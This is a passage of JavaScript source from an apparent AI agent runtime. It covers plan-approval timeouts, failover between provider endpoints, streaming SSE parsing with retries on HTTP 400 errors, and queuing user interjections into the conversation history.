        settleIntervention(sessionId, planId, decision && decision.decision === 'approve' ? 'approved' : 'rejected', { decidedBy: decision && decision.decision === 'approve' ? 'user' : 'auto', note: decision && decision.note ? String(decision.note).slice(0, 500) : '' });
      }
      try { onEvent({ type: 'plan_decision', planId, decision: decision && decision.decision === 'approve' ? 'approve' : 'reject', note: decision && decision.note, ...(decision?.expired ? { expired: true } : {}) }); } catch { /* stream gone */ }
      resolve(decision);
    };
    const timer = setTimeout(() => {
      const note = 'plan approval timed out';
      const entry = pendingPlans.get(planId);
      runAutomaticInterventionDecision({
        missionId: sessionId, interventionId: planId, source: 'timeout_plan', decidedBy: 'timeout',
        idempotencyKey: `timeout:${planId}`, payload: { action: 'reject', feedback: note },
      }, () => {
        if (pendingPlans.get(planId) !== entry || (entry && entry.commandApplying)) return;
        pendingPlans.delete(planId);
        settle({ decision: 'reject', note, expired: true });
      });
      // 123-M1:计划审批与权限请求同一条口径 —— 无人值守回合等 schedulerAskWaitMinutes,到时仍是【拒】。
    }, schedulerAskWaitOverrideMs(sessionId) || promptWaitMs(timeoutMs));   // 0 = 不限时(04 promptWaitMs)
    const entry = { resolve: settle, sessionId, timer, markdown: String(markdown || '') };
    pendingPlans.set(planId, entry);
    if (signal?.aborted) cancel();
    else signal?.addEventListener('abort', cancel, { once: true });
  });
  return typeof PermissionWaitHooks === 'undefined' ? answer : PermissionWaitHooks.wait(sessionId, answer);
}

// v1.0-S6 (B): provider endpoint FAILOVER (备用端点故障转移). Strict boundary — we switch endpoints ONLY on a
// PRE-FIRST-BYTE failure, because a mid-stream re-issue would REPLAY already-emitted content (duplication).
//   • connect-class transport failure (the socket never delivered a usable response): ECONNREFUSED /
//     ETIMEDOUT / ENOTFOUND / EHOSTUNREACH / EAI_AGAIN / ECONNRESET / TLS handshake failure / a generic
//     "fetch failed" the runtime raised before any body byte;
//   • HTTP 502 / 503 / 504 observed at the RESPONSE-HEADER stage (upstream gateway unavailable).
// NOT a failover trigger (换端点无益 or would mask a real error): 400/401/403/404/422/429 (auth/request/
// rate-limit — see the caller), and ANY failure once the SSE body has begun streaming (handled by the
// caller's existing error path, never here).
const FAILOVER_HTTP_STATUSES = new Set([502, 503, 504]);
// Connect-class Node error codes worth failing over on (a fresh endpoint may succeed).
const FAILOVER_CONNECT_CODES = new Set(['ECONNREFUSED', 'ETIMEDOUT', 'ENOTFOUND', 'EHOSTUNREACH', 'EAI_AGAIN', 'ECONNRESET']);
// Classify a caught fetch throw (pre-first-byte). Returns a short reason token when it is failover-eligible
// connect-class, else null. Inspects the error's `code` (Node/undici surfaces the syscall code on `.cause`
// too), plus TLS/"fetch failed" message fragments the runtime uses when no `code` is attached.
function failoverConnectReason(err) {
  if (!err) return null;
  const code = String((err && err.code) || (err && err.cause && err.cause.code) || '').toUpperCase();
  if (code && FAILOVER_CONNECT_CODES.has(code)) return 'connect';
  if (/^UND_ERR_(?:HEADERS|BODY)_TIMEOUT$/.test(code)) return null;   // it has the request and is slow (04h patientDispatcher): the same once more takes as long
  const msg = String((err && err.message) || '');
  if (/certificate|tls|ssl|self[- ]signed|handshake|DEPTH_ZERO|UNABLE_TO_VERIFY/i.test(msg)) return 'tls';
  // undici raises a bare "fetch failed" (with the real cause nested) for connect refusals/DNS — treat as connect.
  if (/fetch failed|ECONNREFUSED|ENOTFOUND|ETIMEDOUT|EHOSTUNREACH|ECONNRESET|EAI_AGAIN|network|socket hang up/i.test(msg)) return 'connect';
  return null;
}
// Session-scoped sticky endpoint memory: provider.id → last base that STREAMED successfully this serve
// process. Not persisted (in-memory only, per spec). Cleared implicitly on process exit.
const failoverStickyBase = Object.assign(new Map(), {
  // For five minutes after the switch, then the main address is asked again: its fault was mostly a short one, and a backup can be worse (another price, no such model).
  since: new Map(),
  get(id) { return Date.now() - this.since.get(id) < 5 * 60000 ? Map.prototype.get.call(this, id) : undefined; },
  set(id, base) { if (this.get(id) !== base) this.since.set(id, Date.now()); return Map.prototype.set.call(this, id, base); },
});
function failoverBackupRefused(id, call) { return /^HTTP 4(?:01|03|04|29)\b/.test(call.httpError || '') && failoverStickyBase.delete(id) ? 'refused' : null; }

// 04i 协议登记表要用的环内工具在这里一次填好 —— 04i 直接引用它们会被拽进唯一大 SCC(见 04i 头注)。
// 单文件加载即执行,早于任何一次请求。
Object.assign(ProviderWireHooks, { makeId, redact, cachedInputTokensFromUsage, schemaPointerTarget, repairProviderHistoryPairing, repairProviderHistoryToolArgs });

// 21-E3: 已执行动作的参数历史双视图 —— 纯函数(可 e2e 直测)。execution/audit view 保留完整 rawArgs
// (session.actionAudit + providerHistory 原消息),provider model view 投影为紧凑 envelope。
// 投影纪律:只投影 status=completed 且 sha256 与原始 arguments 可校验的动作;失败/中断/待审批不瘦身;
// 只加/换 arguments 字段,tool_call id/type/function.name 原样保留(pairing 铁律不破坏)。
const ACTION_VIEW_TOOLS = new Set(['file_write', 'file_edit', 'file_delete', 'file_move', 'file_copy', 'archive_zip', 'archive_unzip', 'http_download', 'script_run', 'powershell_run', 'tool_invoke_edit', 'tool_invoke_exec']);
const ACTION_VIEW_MIN_CHARS = 512;

function actionTargetMeta(toolName, args) {
  const input = (args && typeof args === 'object') ? args : {};
  const name = String(toolName || '');
  const pathKey = input.path || input.source || input.destination || input.dest || input.output || input.output_path || input.root || '';
  if (/^(script_run|file_)/.test(name) && pathKey) {
    return { kind: 'path', basename: path.win32.basename(String(pathKey)) }; // win32:模型给的是 Windows 路径,\ 与 / 都认,非 Windows 主机上也只取尾段
  }
  if (name === 'powershell_run') {
    const cmd = String(input.command || '');
    return { kind: 'cmd', basename: cmd.slice(0, 40) || 'powershell' };
  }
  if (/^tool_invoke_/.test(name)) {
    return { kind: 'proxy', basename: String(input.name || '') };
  }
  return { kind: 'path', basename: pathKey ? path.win32.basename(String(pathKey)) : '' };
}

function buildActionEnvelope(toolName, args, rawArgs) {
  const sha256 = crypto.createHash('sha256').update(String(rawArgs || '')).digest('hex');
  const target = actionTargetMeta(toolName, args);
  return {
    _ruyiActionRef: 'action-v1:ref', // 占位;实际 ref 由 audit 条目给出(turnSeq:toolCallId)
    target: { ...target, pathHash: crypto.createHash('sha1').update(String(target.basename || '')).digest('hex').slice(0, 12) },
    operation: String(toolName || ''),
    payload: { chars: Buffer.byteLength(String(rawArgs || ''), 'utf8'), sha256 },
    status: 'completed',
  };
}

// 返回 { history, changed } —— 浅投影:只对命中 audit 且校验通过的 assistant.tool_calls 替换 arguments。
function projectActionModelView(history, auditMap) {
  if (!Array.isArray(history) || !(auditMap instanceof Map) || auditMap.size === 0) return { history, changed: false };
  let changed = false;
  const projected = history.map(m => {
    if (!m || typeof m !== 'object' || m.role !== 'assistant' || !Array.isArray(m.tool_calls)) return m;
    let msgChanged = false;
    const toolCalls = m.tool_calls.map(tc => {
      if (!tc || tc.id == null) return tc;
      const entry = auditMap.get(String(tc.id));
      if (!entry || entry.status !== 'completed' || !entry.sha256) return tc;
      if (!ACTION_VIEW_TOOLS.has(entry.toolName)) return tc; // 防御双保险:仅投影白名单写动作
      const rawArgs = String((tc.function && tc.function.arguments) || '');
      if (Buffer.byteLength(rawArgs, 'utf8') < ACTION_VIEW_MIN_CHARS) return tc;
      if (crypto.createHash('sha256').update(rawArgs).digest('hex') !== entry.sha256) return tc; // 校验失败不投影
      let args; try { args = JSON.parse(rawArgs); } catch { return tc; } // 对抗:A4 malformed arguments 不投影(拒绝生成空 envelope)
      msgChanged = true;
      const env = buildActionEnvelope(entry.toolName, args, rawArgs);
      env._ruyiActionRef = entry.actionRef || env._ruyiActionRef;
      return { ...tc, function: { ...(tc.function || {}), arguments: JSON.stringify(env) } };
    });
    if (!msgChanged) return m;
    changed = true;
    return { ...m, tool_calls: toolCalls };
  });
  return { history: projected, changed };
}

// One streaming chat/completions call. Emits assistant_delta / thinking_delta / raw_line live; returns
// { text, reasoning, toolCalls:[{id,name,rawArgs}], finishReason, httpError, toolsRejected }.
// v1.0-S6 (B): pre-first-byte failures are surfaced structurally so the caller can decide failover:
//   • a caught fetch throw BEFORE any body byte → { transportError, transportReason:<'connect'|'tls'>, ... }
//     (only when failover-eligible; a non-eligible throw — e.g. an AbortError — is re-thrown to the caller);
//   • a non-ok response whose status is 502/503/504 → the returned httpError object also carries
//     { failoverStatus:<502|503|504> } so the caller can advance. A throw that happens AFTER streaming has
//     started still propagates normally (caller's error path; no failover — 防重放).
// 协议(58 号批 1):请求体的形状与流式事件语法都住在 04i 的协议登记表 —— 这里只管传输:发请求、首字节前的传输失败与
// failover 判定、400 归因(工具被拒 / 超窗 / stream_options)、SSE 分帧(空行分事件、多行 data: 拼接、[DONE])、raw_line;
// 每一帧交给 protocol.createStreamDecoder 的解码器,非流式回体交给 protocol.decodeCompletion。调用方(09/08)显式传
// protocol;没传(老调用点、单测)时按请求体形状认(Responses 用 input 项,chat 用 messages)。
async function openAiStreamOnce({ chatUrl, headers, body, ctrl, onEvent, markUsage, rawSeqRef, touch, protocol, allowCompatibilityRetry = true, assertRequest, recordings }) {
  const wire = protocol || providerWireProtocolForBody(body);
  const talkKeys = conversationKeys(body, chatUrl);   // 按改写之前的样子认这条对话、这一回合
  const readable = typeof PrivacyGateway !== 'undefined' && !!PrivacyGateway.active?.();   // 隐私保护开着:思考块、密文一律发不出去
  body = providerBodyWithoutRejected(body, chatUrl, talkKeys, readable);   // 这个端点 + 模型此前点名拒收过的可选字段不再发
  const original = body;
  const prepare = () => recordings.prepare(original, { chatUrl, headers, signal: ctrl?.signal, assertRequest });
  if (recordings) body = await prepare();
  const nativeMedia = body !== original;
  const doFetch = b => providerModelPostOnce({ url: chatUrl, headers, body: b, signal: ctrl ? ctrl.signal : undefined,
    nativeMedia, assertRequest: nativeMedia ? () => { recordings.assertAllowed(); assertRequest?.(); } : assertRequest });
  // Pre-first-byte throw. An abort (user Stop / watchdog) is NOT a failover case — re-throw so the caller's
  // AbortError handling runs. A connect/TLS-class failure is surfaced structurally for the failover decision;
  // anything else is re-thrown to preserve the existing error path & attribution.
  const withPictures = call => { const pictures = ModelSight.pictures(body); return pictures.length ? { ...call, pictures } : call; };   // 13cc: which pictures the request that failed had
  const transportFailure = e => {
    if (e && e.name === 'AbortError') throw e;
    if (e?.code === 'provider.redirected') return { httpError: e.message, text: '', reasoning: '', toolCalls: [] };   // the answer of the address, not a failure to reach it
    const disconnected = providerConnectionReset(e);
    const reason = failoverConnectReason(e) || (disconnected ? 'connect' : null);
    if (reason) return withPictures({ transportError: (e && e.message) ? e.message : String(e), transportReason: reason,
      ...(disconnected ? { disconnected: true } : {}), text: '', reasoning: '', toolCalls: [] });
    throw e;
  };
  let res;
  try {
    res = await doFetch(body);
    // Only pre-stream media validation failures can remove a modality. Keep local
    // function tools and the other modality. Each modality can be removed once.
    while (nativeMedia && [400, 413, 415, 422].includes(res.status)) {
      const detail = await res.clone().text().catch(() => '');
      if (!recordings.reject(res.status, detail)) break;
      await res.body?.cancel();
      touch();
      body = await prepare();
      res = await doFetch(body);
    }
  } catch (e) { return transportFailure(e); }
  touch();
  // 400 的归因顺序(每一步都因为一次误判才排在那里):
  //   1) 【确凿】的超窗信号(OpenAI 的 code context_length_exceeded / "maximum context length")最先:OpenAI 的超窗报文会写
  //      "…11000 in the functions",放在后面就会被当成「工具被拒」,整回合去掉工具、永远不压缩;
  //   2) 协议字段的明确拒收(采样参数、缓存提示):报文可能带 tool_result 等路径,不能据此判成工具不支持;
  //      参数结构里有它不认的词,换成最基本的写法重打;仍然点名某一个工具不合格的,只去掉那一个;
  //   3) 报文真在说「不支持工具」(04i providerToolsUnsupported)→ toolsRejected,调用方去掉工具再打一次。只出现 tool / function 字样
  //      不算:一个工具名不合法、tool_choice 不认都曾让整回合悄悄失去全部工具;
  //   4) 其余超窗写法(tools 拒绝报文可能带 "in this context",所以排在 3 之后;'invalid_request_error' 是所有 400 的标准 type,不算);
  //   5) 点名某个可选字段(思考强度、tool_choice、stream_options;Anthropic 的 thinking / output_config / 签名失效的思考块)→ 只去掉它。
  // 重打至多 8 次:每次都少带一样,一发里先后拒几样的网关才不会让回合失败。保留媒体的禁止重放开关、同一出站断言、取消及用量回调。
  const dropped = [];
  let builtInOnly = false;
  // A compatibility retry may already have removed the closing tool list.
  const overflowFailure = () => allowCompatibilityRetry && !nativeMedia && body.tools?.length && toolChoiceDisabled(body.tool_choice)
    ? { contextOverflow: true, retryWithoutTools: true } : { contextOverflow: true };
  for (let left = allowCompatibilityRetry ? 8 : 0; res && (res.status === 400 || res.status === 422); left -= 1) {
    let t = ''; try { t = await res.text(); } catch { /* ignore */ }
    const restricted = wire.clientRestriction?.(t);
    if (restricted) return withPictures({ httpError: 'HTTP ' + res.status + ': ' + restricted, clientRestricted: true, toolsRejected: false, text: '', reasoning: '', toolCalls: [] });
    const failed = extra => withPictures({ httpError: `HTTP ${res.status}${t ? ': ' + redact(t.slice(0, 500)) : ''}`, ...extra, text: '', reasoning: '', toolCalls: [] });
    const definiteOverflow = /\b(?:model_)?context_(?:(?:length|window)_)?exceeded\b|maximum context length|prompt (?:is )?too long|exceed(?:s|ed)? (?:the )?context (?:window|limit)|上下文.{0,8}(超限|过长|超出|已满)/i.test(t) && isContextOverflowError('HTTP 400: ' + t);
    if (definiteOverflow) return failed(overflowFailure());
    if (ModelSight.refuses(t) && ModelSight.pictures(body).length) return failed({ picturesRefused: true });   // 13cc sends it again without them
    const ctx = { url: chatUrl, dropped, simplifyTools: plainToolSchemas, readable, ...talkKeys };   // url:学到的拒收与 max_tokens 上限都记在「这个端点 + 这个模型」名下
    let retryBody = left > 0 ? wire.retryBeforeToolsOn400(body, t, ctx) || retryWithFittedHistory(body, t, ctx) || retryWithSystemText(body, t, dropped) || retryWithFewerTools(body, t, dropped) || retryWithToolDefinitions(body, t, dropped) : null;
    if (!retryBody) {
      const requestHasTools = Array.isArray(body.tools) && body.tools.length > 0;
      if (requestHasTools && providerToolsUnsupported(t, body)) return failed({ toolsRejected: true });
      if (isContextOverflowError('HTTP ' + res.status + ': ' + t)) return failed(overflowFailure());
      retryBody = left > 0 ? wire.retryOn400(body, t, ctx) || retryVagueRefusal(body, t, ctx) : null;
      // 办法用完、说的还是工具:先只带内置工具再试一次;连这也不行就让调用方不带工具把话答完(toolsUnclear:不当成「这家不支持工具」记住)。
      if (!retryBody && allowCompatibilityRetry && requestHasTools && !builtInOnly) { builtInOnly = true; retryBody = retryWithBuiltInTools(body, t, dropped, talkKeys.turn); }
      if (!retryBody) {
        return failed(allowCompatibilityRetry && requestHasTools && providerToolComplaint(t) ? { toolsRejected: true, toolsUnclear: true } : { toolsRejected: false });
      }
    }
    body = retryBody;
    try { res = await doFetch(body); } catch (e) { return transportFailure(e); }
    touch();
  }
  if (!res || !res.ok) {
    let d = ''; if (res) { try { d = await res.text(); } catch { /* ignore */ } }
    const restricted = wire.clientRestriction?.(d);
    if (restricted) return withPictures({ httpError: 'HTTP ' + res.status + ': ' + restricted, clientRestricted: true, toolsRejected: false, text: '', reasoning: '', toolCalls: [] });
    // v1.0-S6 (B): tag a gateway-unavailable status (502/503/504) so the caller can fail over to a backup
    // endpoint. This is still a pre-first-byte failure (we только read the error body, not an SSE stream).
    // Auth/request/rate-limit statuses (401/403/400/404/422/429) carry NO failoverStatus → caller won't switch.
    const failoverStatus = (res && FAILOVER_HTTP_STATUSES.has(res.status)) ? res.status : undefined;
    // 「工具被拒」只在 400 / 422(请求体校验类)时才有意义:修前对【所有】非 ok 状态都按 /tool|function/ 打标,
    // 一发 500 的正文里带 "function dispatcher" 就让 09 整回合去掉工具重打、回合还报 ok:true。
    const overflow = res && isContextOverflowError('HTTP ' + res.status + ': ' + d);
    const toolsRejectedStatus = !overflow && Boolean(res && [400, 404, 422].includes(res.status));   // 404:OpenRouter 的「No endpoints found that support tool use」
    // Retry-After(429 / 503 常带;秒或 HTTP 日期,封顶 30 s):带出给调用方的退避取 max(自己的退避, 它)。没有 / 认不出不带这个键。
    const retryAfterMs = res && res.headers && typeof res.headers.get === 'function' ? providerRetryAfterMs(name => res.headers.get(name), Date.now()) : 0;
    return withPictures({ httpError: `HTTP ${res ? res.status : '?'}${d ? ': ' + redact(d.slice(0, 500)) : ''}`, toolsRejected: toolsRejectedStatus && providerToolsUnsupported(d, body), ...(overflow ? overflowFailure() : {}), failoverStatus, ...(retryAfterMs > 0 ? { retryAfterMs } : {}), text: '', reasoning: '', toolCalls: [] });
  }
  if (rememberProviderRejections(chatUrl, body.model, dropped)) RUYI_EVENTS.emit('provider.effort_refused', {});
  const compat = dropped.length ? { dropped } : {};   // 调用方据此告诉用户「思考强度没发出去」
  // Non-streaming fallback: single JSON body. The protocol decoder normalizes it to the same
  // { text, reasoning, toolCalls } shape so every caller is protocol-agnostic.
  // 无视 stream:true、直接回一整份 application/json 的网关也走这里:按 SSE 分帧读它一行 data: 都找不到,
  // 修前返回空回答(工具调用、正文全丢)。content-type 声明了 event-stream 的仍按流读。
  const contentType = String((res.headers && typeof res.headers.get === 'function' && res.headers.get('content-type')) || '');
  const jsonBody = /\bjson\b/i.test(contentType) && !/event-stream/i.test(contentType);
  // 200 + 网页:地址填错落到了网关首页、登录页或公司代理的拦截页。修前报成「流意外结束」、归到断网,用户被支去查网络。
  const webPage = () => withPictures({ httpError: 'HTTP ' + res.status + ': the address returned a web page (text/html), not a model reply; check the Base URL and the protocol', webPage: true, text: '', reasoning: '', toolCalls: [] });
  if (/\btext\/html\b/i.test(contentType)) { try { await res.body?.cancel(); } catch { /* 连接已断 */ } return webPage(); }
  const withPlainArgs = calls => (calls || []).map(tc => (tc.rawArgs === undefined ? tc : { ...tc, rawArgs: providerToolArgsUnwrapped(tc.rawArgs) }));
  const fromJson = j => {
    const d = wire.decodeCompletion(providerCleanFailure(j, headers), { requestModel: body.model });
    // 回体本身装着失败(200 + 顶层 error、Responses status:'failed'、Anthropic type:'error' / refusal):与流式分支一致地报 httpError。
    // 修前这里把 failed / failedDetail 全丢了,落成「空回复」,真因(额度用尽 / 拒答 / 服务端报错)用户看不到。用量照记(失败那一发也花了钱)。
    if (d.usage) markUsage(d.usage);
    if (d.failureText) {
      const failure = { text: d.text, reasoning: d.reasoning, finishReason: 'error', toolCalls: [], httpError: redact(String(d.failureText).slice(0, 500)), providerResponseId: d.responseId };
      if ((d.hadOutput || d.text || d.reasoning || d.toolCalls?.length) && (providerCallIsTransient(failure) || providerRefusal(failure))) failure.hadOutput = true;
      return withPictures(failure);
    }
    // E6: surface reasoning before content, matching the streaming order (a non-streaming endpoint's reasoning
    // chain used to be invisible in the UI).
    if (d.reasoning) onEvent({ type: 'thinking_delta', text: d.reasoning });
    if (d.text) onEvent({ type: 'assistant_delta', text: d.text });
    return { text: d.text, reasoning: d.reasoning, toolCalls: withPlainArgs(d.toolCalls), finishReason: d.finishReason, providerResponseId: d.responseId, ...(d.providerBlocks ? { providerBlocks: d.providerBlocks } : {}), ...(d.reasoningInline ? { reasoningInline: true } : {}), ...replayExtras(d.reasoningDetails, d.extraContent), ...compat };
  };
  if (!res.body || typeof res.body.getReader !== 'function' || jsonBody) {
    let j;
    try { j = await res.json(); }
    catch (error) {
      if (error?.name === 'AbortError' || ctrl?.signal.aborted) throw error;
      if (providerConnectionReset(error)) return withPictures({ httpError: providerThrownErrorText(error), transportError: providerThrownErrorText(error), transportReason: 'connect', disconnected: true, text: '', reasoning: '', toolCalls: [] });
      j = null;
    }
    return fromJson(j);
  }
  const reader = res.body.getReader();
  const decoder = new TextDecoder('utf-8');
  let buf = '', done = false, unreadable = false;
  let sawEvent = false, head = '';   // 还没见到任何 data: 行时的原文(封顶),用来认「标错类型的 JSON / 网页」
  // A queue may send only heartbeats for a long time before the first token. They keep
  // the turn alive up to this limit. After the first output only output counts.
  const heartbeatUntil = Date.now() + (Number(process.env.WCW_STREAM_HEARTBEAT_MS) || 20 * 60 * 1000); // env is a test seam
  let started = false, report;
  const progress = () => { started = true; touch(); };
  const wireDecoder = wire.createStreamDecoder({
    onEvent: event => { progress(); onEvent(event); }, onProgress: progress, markUsage: (usage, early) => { report = { usage, early }; }, requestModel: body.model,
  });
  const finish = () => {
    const out = wireDecoder.finish();
    if (report) {
      const cut = report.early ?? (!done && !wireDecoder.over?.());
      markUsage(report.usage, cut, cut ? out.toolCalls.map(tc => tc.rawArgs).join('') : '');
    }
    return out;
  };
  // Process ONE decoded SSE event object (already JSON-parsed): raw_line first, then the protocol's event grammar.
  // Returns true when this event terminates the stream (responses' completed/incomplete/failed; chat keeps
  // relying on the `[DONE]` sentinel inside handleEventBlock).
  const processEvt = (evt, rawStr) => {
    const clean = providerCleanFailure(evt, headers);   // an error event may repeat what was sent
    onEvent({ type: 'raw_line', line: clean === evt ? rawStr : JSON.stringify(clean), seq: rawSeqRef.n++ });
    return wireDecoder.feed(clean);
  };
  // E5: standard SSE framing. Events are separated by a BLANK line; within one event, multiple `data:` field
  // lines concatenate (joined by '\n') into a single payload before parsing (per the WHATWG SSE spec). The
  // old parser split on every '\n' and JSON.parsed each `data:` line alone, so an endpoint that spread one
  // JSON object across several `data:` lines (some intranet proxies / self-hosted gateways do) lost the whole
  // frame. To stay backward compatible with the overwhelmingly common one-JSON-per-line shape, when a
  // multi-line event's combined payload does not parse we fall back to parsing each data line on its own.
  const handleEventBlock = block => {
    const dataLines = [];
    for (let rawLine of block.split('\n')) {
      rawLine = rawLine.replace(/\r$/, '');
      if (!rawLine || rawLine.startsWith(':')) continue;   // blank line or comment
      if (!rawLine.startsWith('data:')) continue;          // ignore event:/id:/retry: fields
      dataLines.push(rawLine.slice(5).replace(/^ /, ''));  // strip 'data:' + one optional leading space (SSE)
    }
    if (!dataLines.length) return false;
    sawEvent = true; head = '';
    const joined = dataLines.join('\n').trim();
    if (joined === '') return false;
    if (joined === '[DONE]') return true;
    const combined = safeJsonParse(joined);
    if (combined) return processEvt(combined, joined); // true = terminal event (responses completed/incomplete/failed)
    // Combined payload did not parse -> treat each data line as its own complete JSON (classic shape).
    for (const dl of dataLines) {
      const d = dl.trim();
      if (!d) continue;
      if (d === '[DONE]') return true;
      const evt = safeJsonParse(d);
      if (evt && processEvt(evt, d)) return true;
      if (!evt && !wireDecoder.over?.() && (d.startsWith('{') || /"(?:choices|delta|tool_calls|arguments|partial_json)"\s*:/.test(d))) {
        // Ignore non-finite counters only if the entire record can be identified as usage alone.
        const counts = safeJsonParse(d.replace(/:\s*(?:NaN|-?Infinity)\b/g, ':null'));
        if (!counts?.usage || Object.keys(counts).some(k => !['id', 'object', 'created', 'model', 'system_fingerprint', 'usage', 'choices'].includes(k))
            || 'choices' in counts && !(Array.isArray(counts.choices) && !counts.choices.length)) unreadable = true;
      }
    }
    return false;
  };
  while (!done) {
    let r;
    try { r = await reader.read(); }
    catch (e) {
      // 流中途断线:undici 抛的是 TypeError('terminated'),真因(other side closed / UND_ERR_SOCKET / ECONNRESET)只挂在 e.cause。
      // 把它并进 message(原错误对象照旧上抛,name / cause / 栈都在):回合的 errorMsg 与 errorClass 才看得出这是掉线。
      // 中止(用户 Stop / 看门狗)原样上抛,09 靠 e.name === 'AbortError' 认它。
      if (e && e.name !== 'AbortError' && e.cause) { try { e.message = providerThrownErrorText(e); } catch { /* 只读 message:保持原样 */ } }
      const partial = finish();
      if (!ctrl?.signal?.aborted && providerConnectionReset(e)) {
        if (!partial.hadOutput && !partial.text && !partial.reasoning && !partial.toolCalls?.length && !partial.finishReason) {
          return withPictures({ ...partial, httpError: e.message, transportError: e.message, transportReason: 'connect', disconnected: true });
        }
      }
      throw e;
    }
    if (r.done) break;
    // SSE comments, pings and empty deltas are not model progress. Decoders signal actual text, thinking and tool work.
    if (!started && Date.now() < heartbeatUntil) touch();
    const piece = decoder.decode(r.value, { stream: true });
    buf += piece;
    if (!sawEvent && head.length < 4 * 1024 * 1024) head += piece;
    let m;
    // Consume every COMPLETE event (terminated by a blank line); leave any trailing partial in buf.
    while ((m = /\r?\n\r?\n/.exec(buf)) !== null) {
      const block = buf.slice(0, m.index);
      buf = buf.slice(m.index + m[0].length);
      if (handleEventBlock(block)) { done = true; break; }
    }
  }
  // Flush a trailing event that arrived without a terminating blank line (some servers omit the final one).
  if (!done && buf.trim()) done = handleEventBlock(buf);
  if (!done && !sawEvent && head.trim()) {
    if (/^\s*(?:<!doctype html|<html\b)/i.test(head)) return webPage();
    const j = safeJsonParse(head.trim());   // 整份 JSON 回体,只是 content-type 没标成 json(text/plain 等)
    if (j && typeof j === 'object') return fromJson(j);
  }
  const out = Object.assign(finish(), compat);
  if (out.toolCalls) out.toolCalls = withPlainArgs(out.toolCalls);
  // 截断的流:连接干净地关了,却既没有终止信号([DONE] / responses 的 completed·incomplete·failed / anthropic 的
  // message_stop)也没有 finish_reason —— 上游中途断了。修前半截回答被当作完整的成功回复落盘;现在走 httpError
  // (不带状态码,调用方不会重打,防重放)。有 finish_reason 的(个别网关省掉 [DONE])照旧算完整。
  if (!done && !out.httpError && !out.finishReason) {
    out.httpError = 'stream ended unexpectedly (connection closed before a finish_reason or end-of-stream marker)';
    // 一个字都还没出就断了:与首字节前的断线同一回事,重试不会重放任何内容。
    if (!out.hadOutput && !out.text && !out.reasoning && !out.toolCalls?.length) Object.assign(out, { disconnected: true, transportError: out.httpError, transportReason: 'connect' });
  }
  // What is left may say the opposite. Calls are turned down as incomplete (06x toolArgsRefusal), and the model asks again; words alone end like a cut connection.
  if (unreadable && !out.httpError) {
    const calls = (out.toolCalls || []).filter(tc => !tc.serverSide);
    for (const tc of calls) tc.rawArgs += ' …';
    if (!calls.length) out.httpError = 'stream ended unexpectedly (a piece of it could not be read)';
  }
  if (out.httpError && out.toolCalls?.some(tc => !tc.serverSide || tc.item?.status !== 'completed') && (providerCallIsTransient(out) || providerRefusal(out))) out.hadOutput = true;
  return out.httpError ? withPictures(out) : out;
}

// v0.8-S7: drain the steering queue at a SAFE injection point (§4 A3). Called ONLY at the iteration
// boundary (loop top, before the next API call). A steer is a plain user string queued by /api/steer
// while this turn is live. For each queued item we:
//   • push a `[用户插话] <text>` user message into providerHistory — this is legal ONLY at a boundary
//     where the previous assistant/tool block is COMPLETE AND CONTIGUOUS (an assistant.tool_calls message
//     followed immediately by all its role:'tool' replies, nothing wedged between). The loop top satisfies
//     that: it runs after `continue`, which followed the full tool batch + its tool messages. Draining
//     between tools of one batch would break contiguity (assistant → tool₁ → user → tool₂ = 400 on strict
//     providers) and buys nothing — a steer is only consumed by the NEXT API call anyway;
//   • mirror it into session.messages with steered:true (additive marker) so the UI + a reload show it;
//   • emit a `steered` event (§7.3) so a live UI can render/dedup it;
//   • saveSession so a crash mid-turn doesn't lose the injected instruction.
// Returns the number of items injected (0 when the queue was empty).
function hasInterruptingSteer(reg) {
  // Legacy internal callers can still enqueue strings. API additions use explicit delivery modes.
  return !!(reg && Array.isArray(reg.steerQueue) && reg.steerQueue.some(item => typeof item === 'string' || item.mode === 'interrupt'));
}

// save: false = the end of the turn saves right after this, and it knows whether a newer turn owns the conversation by now.
async function drainSteerQueue(reg, session, onEvent, save = true) {
  if (!reg || !Array.isArray(reg.steerQueue) || reg.steerQueue.length === 0) return 0;
  const items = reg.steerQueue.splice(0, reg.steerQueue.length);
  const imageBatchStart = session.providerHistory.length;
  for (const text of items) {
    const t = String((typeof text === 'string' ? text : text.text) || ''), queueId = text.queueId;
    const work = text.meta ? buildDeliveryRevisionPrompt(text.meta) : '';
    let attachments = Array.isArray(text && text.attachments) ? text.attachments : [], content, failedAttachmentIds;
    // 队列已经清空,读附件时抛错会把这一句和后面每一句都带走,还会弄断回合(受保护的图片只留一分钟)。附件读不到就只留下话,并说出来。
    try {
      if (save) await reg.recordings?.attachments(attachments);   // 回合已经结束就不再读录音录像:它这时只会拒绝
      if (save && (reg.vision === false || reg.readWords)) {
        try { await VisualMediaHooks.words?.(attachments, session, reg.signal); }
        catch (error) { if (!reg.signal?.aborted) throw error; }   // Stop cancels OCR, the queued attachment is still valid.
      }
      const prompt = '[用户插话] ' + t + buildAttachmentPrompt(attachments) + work;
      content = reg.vision === true && VisualPipeline.hasImageAttachment(attachments, { protectedNative: true })
        ? await VisualPipeline.buildUserContentParts(prompt, attachments) : prompt;
    } catch (error) {
      failedAttachmentIds = attachments.map(file => file?.id); attachments = []; content = '[用户插话] ' + t + '\n(随这句话来的附件没有读到)' + work;
      logEvent({ kind: 'steer_attachment_failed', sessionId: session.id, error: String(error?.code || error?.name || 'error') });
      try { onEvent({ type: 'stderr', text: '[插话] 随这句话来的附件没有读到(图片放得太久会过期),话本身已经带上;需要的话请重新添加附件' }); } catch { /* stream gone */ }
    }
    session.providerHistory.push({ role: 'user', content, ...(text.meta?.origin ? { meta: text.meta } : {}) });
    reg.pendingPictures?.add(session.providerHistory.at(-1));
    session.messages.push({ role: 'user', content: t, ...(text.meta ? { meta: text.meta } : {}), ...(attachments.length ? { attachments } : {}), queueId, failedAttachmentIds, turnSeq: session.turnSeq, steered: true, createdAt: nowIso() });
    try { onEvent({ type: 'steered', steerId: text.steerId, text: t, work: text.meta?.workRef, queueId, failedAttachmentIds, ...(attachments.length ? { attachments } : {}) }); } catch { /* stream gone */ }
  }
  if (reg.vision === true) VisualPipeline.pruneOldImages(session.providerHistory, imageBatchStart, reg.visionHistoryBudget);
  if (save) await saveSession(session);
  return items.length;
}

// v0.9-S6 (子代理): run a self-contained SUB-TURN for an orchestrate_agents node. It is a miniature of runOpenAiTurn's
// tool loop, deliberately WITHOUT: plan mode, steering, session.messages/providerHistory writes, and (禁嵌套) the
// agent tools in its own tool set. Key isolation properties:
//   • independent `subHistory` — the sub-turn NEVER reads or writes the parent's session.providerHistory, so
//     the parent's pairing铁律 is untouched (the parent sees exactly one orchestrate_agents tool_call ↔ one envelope);
